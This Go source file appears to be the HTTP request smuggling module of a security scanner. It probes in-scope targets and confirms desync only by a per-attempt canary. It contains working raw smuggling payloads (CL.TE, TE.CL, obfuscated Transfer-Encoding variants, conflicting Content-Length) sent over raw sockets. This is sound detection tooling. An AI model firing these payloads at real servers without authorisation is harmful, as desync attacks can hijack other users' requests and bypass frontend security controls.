package modules

import (
	"bufio"
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/akha-security/akca/engine/internal/httpclient"
	"github.com/akha-security/akca/engine/internal/verification"
)

type smugglingVariant struct {
	name        string
	title       string
	description string
	buildRawReq func(host, path, canary string) string
}

var smugglingVariants = []smugglingVariant{
	{
		name:        "cl_te",
		title:       "HTTP Request Smuggling (CL.TE)",
		description: "Frontend proxy uses Content-Length while backend uses Transfer-Encoding, allowing HTTP request smuggling.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_cl",
		title:       "HTTP Request Smuggling (TE.CL)",
		description: "Frontend proxy uses Transfer-Encoding while backend uses Content-Length, allowing HTTP request smuggling.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n5e\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nContent-Length: 10\r\n\r\nx=\r\n0\r\n\r\n",
				path, host, canary, host)
			return smuggledBody
		},
	},
	{
		name:        "te_te_space",
		title:       "HTTP Request Smuggling via Header Obfuscation (TE.TE Space)",
		description: "Backend parses obfuscated 'Transfer-Encoding : chunked' header while frontend ignores it.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding : chunked\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_te_tab",
		title:       "HTTP Request Smuggling via Tab Header (TE.TE Tab)",
		description: "Backend parses 'Transfer-Encoding:\\tchunked' header while frontend ignores it.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding:\tchunked\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_te_prefix",
		title:       "HTTP Request Smuggling via Invalid Prefix (TE.TE xchunked)",
		description: "Backend strips invalid prefix 'Transfer-Encoding: xchunked' while frontend ignores it.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding: xchunked\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_te_crlf",
		title:       "HTTP Request Smuggling via Line Wrapping (TE.TE CRLF)",
		description: "Backend accepts multiline 'Transfer-Encoding:\\r\\n chunked' header while frontend normalizes it.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding:\r\n chunked\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_te_dual",
		title:       "HTTP Request Smuggling via Dual Transfer-Encoding (TE.TE Dual)",
		description: "Backend and frontend differ in handling multiple conflicting Transfer-Encoding headers.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_te_comma",
		title:       "HTTP Request Smuggling via Comma-Separated TE (TE.TE Comma)",
		description: "Backend parses comma-separated 'Transfer-Encoding: chunked, identity' header.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding: chunked, identity\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_te_quote",
		title:       "HTTP Request Smuggling via Quoted Value (TE.TE Quote)",
		description: "Backend handles quoted 'Transfer-Encoding: \"chunked\"' while frontend ignores quotation marks.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nTransfer-Encoding: \"chunked\"\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "te_newline_lead",
		title:       "HTTP Request Smuggling via Leading Space Header (TE.TE Lead Space)",
		description: "Backend parses ' Transfer-Encoding: chunked' with leading space.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("0\r\n\r\nGET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\n Transfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), smuggledBody)
		},
	},
	{
		name:        "cl_zero",
		title:       "HTTP Request Smuggling via Zero Content-Length (CL.0 Desync)",
		description: "Backend ignores Content-Length: 0 on POST requests and treats trailing payload as subsequent request.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("GET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X\r\n\r\n", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, smuggledBody)
		},
	},
	{
		name:        "cl_cl_conflict",
		title:       "HTTP Request Smuggling via Conflicting Content-Length (CL.CL Conflict)",
		description: "Backend and frontend differ in resolving conflicting multiple Content-Length headers.",
		buildRawReq: func(host, path, canary string) string {
			smuggledBody := fmt.Sprintf("GET /akca-smuggle-%s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X\r\n\r\n", canary, host)
			return fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nContent-Length: %d\r\nConnection: keep-alive\r\n\r\n%s",
				path, host, len(smuggledBody), len(smuggledBody)+50, smuggledBody)
		},
	},
}

const rawSmugglingProxyUnsupported = "raw protocol checks skipped because the configured proxy is required"

func (r *Runner) runHTTPSmuggling(ctx context.Context, target ScanTarget) []ModuleFinding {
	if strings.TrimSpace(r.cfg.ProxyURL) != "" {
		r.emitSkip("http_smuggling", target, rawSmugglingProxyUnsupported)
		return nil
	}
	if ok, reason := r.shouldRunModule("http_smuggling", target); !ok {
		r.emitSkip("http_smuggling", target, reason)
		return nil
	}
	u, err := url.Parse(target.EndpointURL)
	if err != nil || u.Hostname() == "" || !r.scope.IsInScope(target.EndpointURL) {
		r.emitSkip("http_smuggling", target, "target URL is invalid or outside scan scope")
		return nil
	}
	// Request smuggling is a protocol/path property, not a parameter finding.
	// Do not inherit an arbitrary query/header parameter from target expansion.
	target.Method = http.MethodGet
	target.Parameter = ""
	target.Location = ""
	target.Profile.ParameterLocation = ""
	baseline, err := r.cachedEmptyProbe(ctx, target)
	if err != nil {
		r.emitSkip("http_smuggling", target, "HTTP baseline failed: "+err.Error())
		return nil
	}
	if baseline.Response.StatusCode >= 500 {
		r.emitSkip("http_smuggling", target, "HTTP baseline returned an unusable server error")
		return nil
	}
	path := u.RequestURI()
	if path == "" {
		path = "/"
	}
	normal := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n", path, u.Host)
	// A clean same-connection sequence is the protocol negative control.
	control, err := r.rawSmugglingExchange(ctx, target, normal, normal)
	noteRawProtocolExchange(ctx, control, err)
	if err != nil {
		r.emitSkip("http_smuggling", target, "raw protocol negative control failed: "+err.Error())
		return nil
	}
	if control.Response.InitialStatus < 200 || control.Response.InitialStatus >= 400 ||
		control.Response.StatusCode < 200 || control.Response.StatusCode >= 400 {
		r.emitSkip("http_smuggling", target, "raw protocol negative control returned an unusable status")
		return nil
	}
	var out []ModuleFinding
	for _, variant := range smugglingVariants {
		// CL:0 followed by a complete GET is ordinary HTTP pipelining. It cannot
		// establish a proxy/backend parser disagreement by itself.
		if variant.name == "cl_zero" {
			continue
		}
		if ctx.Err() != nil {
			break
		}
		var runs []httpclient.RequestResponse
		var lastCanary string
		for i := 0; i < 2; i++ {
			canary := randomProbeToken()
			attack := variant.buildRawReq(u.Host, path, canary)
			rr, e := r.rawSmugglingExchange(ctx, target, attack, normal)
			noteRawProtocolExchange(ctx, rr, e)
			if e != nil {
				break
			}
			// A rejected ambiguous request followed by a 4xx only proves parser
			// rejection. It does not prove that a queued request crossed a
			// frontend/backend parsing boundary.
			if rr.Response.InitialStatus < 200 || rr.Response.InitialStatus >= 400 {
				r.noteSmugglingStatusOnly(target, variant.name, rr, control, "ambiguous request rejected before follow-up")
				break
			}
			if !smugglingCanaryResponse(rr.Response, canary) {
				r.noteSmugglingStatusOnly(target, variant.name, rr, control, "queued response did not contain the per-attempt canary")
				break
			}
			runs = append(runs, rr)
			lastCanary = canary
		}
		if len(runs) != 2 {
			continue
		}
		signal := "http_desync_" + variant.name
		p := defaultPayload("http_smuggling", signal, lastCanary, signal)
		f := r.verifyAndBuildWithCandidate(ctx, "http_smuggling", target, p, baseline, runs[1], signal, false, false, "", "", func(c *verification.Candidate) {
			c.RequestedProofType = verification.ProofProtocolDesync
			c.NegativeControlSet = true
			c.NegativeControlOK = true
			c.TypedReplayHits = []bool{true, true}
			c.Observations = append(c.Observations, r.observation("http_smuggling", target, verification.RoleNegativeControl, 1, control), r.observation("http_smuggling", target, verification.RolePositiveReplay, 2, runs[0]))
		})
		if f != nil {
			f.Severity = "critical"
			f.Title = variant.title
			f.Description = variant.description + " Two independent raw connections reproduced their distinct per-attempt canary responses, both absent from the clean same-connection control."
			f.Evidence.RawRequest = runs[1].Request.Body
			r.recordFinding(ctx, &out, f, "http_smuggling", signal)
			return out
		}
	}
	return out
}

func smugglingCanaryResponse(response httpclient.ResponseRecord, canary string) bool {
	if strings.TrimSpace(canary) == "" || response.StatusCode <= 0 || smugglingParserRejection(response) {
		return false
	}
	marker := canary
	if !strings.HasPrefix(marker, "akca-smuggle-") {
		marker = "akca-smuggle-" + marker
	}
	return strings.Contains(response.Body, marker)
}

func smugglingParserRejection(response httpclient.ResponseRecord) bool {
	lower := strings.ToLower(response.Body)
	for _, marker := range []string{
		"invalid header", "malformed header", "malformed request", "bad request",
		"invalid request", "request header too large", "invalid content-length",
		"invalid transfer-encoding", "invalid chunk", "request rejected",
	} {
		if strings.Contains(lower, marker) {
			return true
		}
	}
	switch response.StatusCode {
	case http.StatusBadRequest, http.StatusLengthRequired, http.StatusRequestEntityTooLarge,
		http.StatusRequestURITooLong, http.StatusRequestHeaderFieldsTooLarge,
		http.StatusNotImplemented:
		return true
	}
	return isInfrastructureError(response.StatusCode)
}

func (r *Runner) noteSmugglingStatusOnly(target ScanTarget, variant string, probe, control httpclient.RequestResponse, reason string) {
	if probe.Response.StatusCode < 400 || probe.Response.StatusCode > 599 ||
		probe.Response.StatusCode == control.Response.StatusCode {
		return
	}
	r.emitOnce("http-smuggling-status-only:"+target.EndpointURL, "verification_suppressed",
		"HTTP smuggling status anomaly was suppressed because no queued canary response was proven", map[string]interface{}{
			"scan_id": r.scanID, "module": "http_smuggling", "endpoint": target.EndpointURL,
			"variant": variant, "signal": "status_only_parser_anomaly",
			"probe_status": probe.Response.StatusCode, "control_status": control.Response.StatusCode,
			"proof_type": verification.ProofProtocolDesync, "proof_satisfied": false,
			"reasons": []string{reason, "missing_per_attempt_canary"},
		})
}

func (r *Runner) rawSmugglingExchange(ctx context.Context, target ScanTarget, first, second string) (httpclient.RequestResponse, error) {
	if strings.TrimSpace(r.cfg.ProxyURL) != "" {
		return httpclient.RequestResponse{}, fmt.Errorf("%s", rawSmugglingProxyUnsupported)
	}
	u, err := url.Parse(target.EndpointURL)
	if err != nil {
		return httpclient.RequestResponse{}, err
	}
	port := u.Port()
	if port == "" {
		port = "80"
		if u.Scheme == "https" {
			port = "443"
		}
	}
	reserve := func() error {
		if g, ok := r.client.(interface {
			ReserveExternal(context.Context, string, string) error
		}); ok {
			return g.ReserveExternal(ctx, target.EndpointURL, "raw_tcp")
		}
		return nil
	}
	if err = reserve(); err != nil {
		return httpclient.RequestResponse{}, err
	}
	conn, err := dialTarget(ctx, net.JoinHostPort(u.Hostname(), port), u.Scheme == "https", u.Hostname(), r.cfg.InsecureSkipVerify)
	if err != nil {
		return httpclient.RequestResponse{}, err
	}
	defer conn.Close()
	setConnDeadline(conn, ctx, 6*time.Second)
	reader := bufio.NewReader(conn)
	if _, err = io.WriteString(conn, first); err != nil {
		return httpclient.RequestResponse{}, err
	}
	firstStatus, _ := readHTTPResponse(reader)
	if firstStatus == 0 {
		return httpclient.RequestResponse{}, fmt.Errorf("raw protocol response unavailable")
	}
	if err = reserve(); err != nil {
		return httpclient.RequestResponse{}, err
	}
	if _, err = io.WriteString(conn, second); err != nil {
		return httpclient.RequestResponse{}, err
	}
	status, body := readHTTPResponse(reader)
	if status == 0 {
		return httpclient.RequestResponse{}, fmt.Errorf("raw protocol follow-up unavailable")
	}
	return httpclient.RequestResponse{
		Request:  httpclient.RequestRecord{Method: "POST", URL: target.EndpointURL, Body: first + second},
		Response: httpclient.ResponseRecord{StatusCode: status, InitialStatus: firstStatus, Body: body},
	}, nil
}

func noteRawProtocolExchange(ctx context.Context, rr httpclient.RequestResponse, err error) {
	if err == nil {
		noteResponse(ctx, rr)
	}
	noteExchange(ctx, err)
}

func dialTarget(ctx context.Context, addr string, useTLS bool, serverName string, skipVerify bool) (net.Conn, error) {
	d := net.Dialer{Timeout: 6 * time.Second}
	conn, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, err
	}
	if useTLS {
		tlsConn := tls.Client(conn, &tls.Config{
			ServerName:         serverName,
			InsecureSkipVerify: skipVerify,
			MinVersion:         tls.VersionTLS10,
			MaxVersion:         tls.VersionTLS13,
		})
		handshakeCtx, cancel := context.WithTimeout(ctx, 6*time.Second)
		defer cancel()
		if err := tlsConn.HandshakeContext(handshakeCtx); err != nil {
			conn.Close()
			return nil, err
		}
		return tlsConn, nil
	}
	return conn, nil
}

func readHTTPResponse(reader *bufio.Reader) (int, string) {
	response, err := http.ReadResponse(reader, &http.Request{Method: http.MethodGet})
	if err != nil {
		return 0, ""
	}
	defer response.Body.Close()
	body, readErr := io.ReadAll(io.LimitReader(response.Body, 8192))
	if readErr != nil {
		return response.StatusCode, string(body)
	}
	return response.StatusCode, string(body)
}

func httpSmugglingSignalConfirmed(signal, body, expectedCanary string, status, baselineStatus int) bool {
	if status <= 0 || !strings.HasPrefix(signal, "http_desync_") || strings.HasPrefix(signal, "http_desync_status_") {
		return false
	}
	variantSignal := strings.TrimPrefix(signal, "http_desync_")
	knownVariant := false
	for _, variant := range smugglingVariants {
		if variantSignal == variant.name {
			knownVariant = true
			break
		}
	}
	if !knownVariant {
		return false
	}
	if strings.TrimSpace(body) == "" || expectedCanary == "" || baselineStatus <= 0 || baselineStatus >= 500 ||
		smugglingParserRejection(httpclient.ResponseRecord{StatusCode: status, Body: body}) {
		return false
	}
	marker := expectedCanary
	if !strings.HasPrefix(marker, "akca-smuggle-") {
		marker = "akca-smuggle-" + marker
	}
	return strings.Contains(body, marker)
}
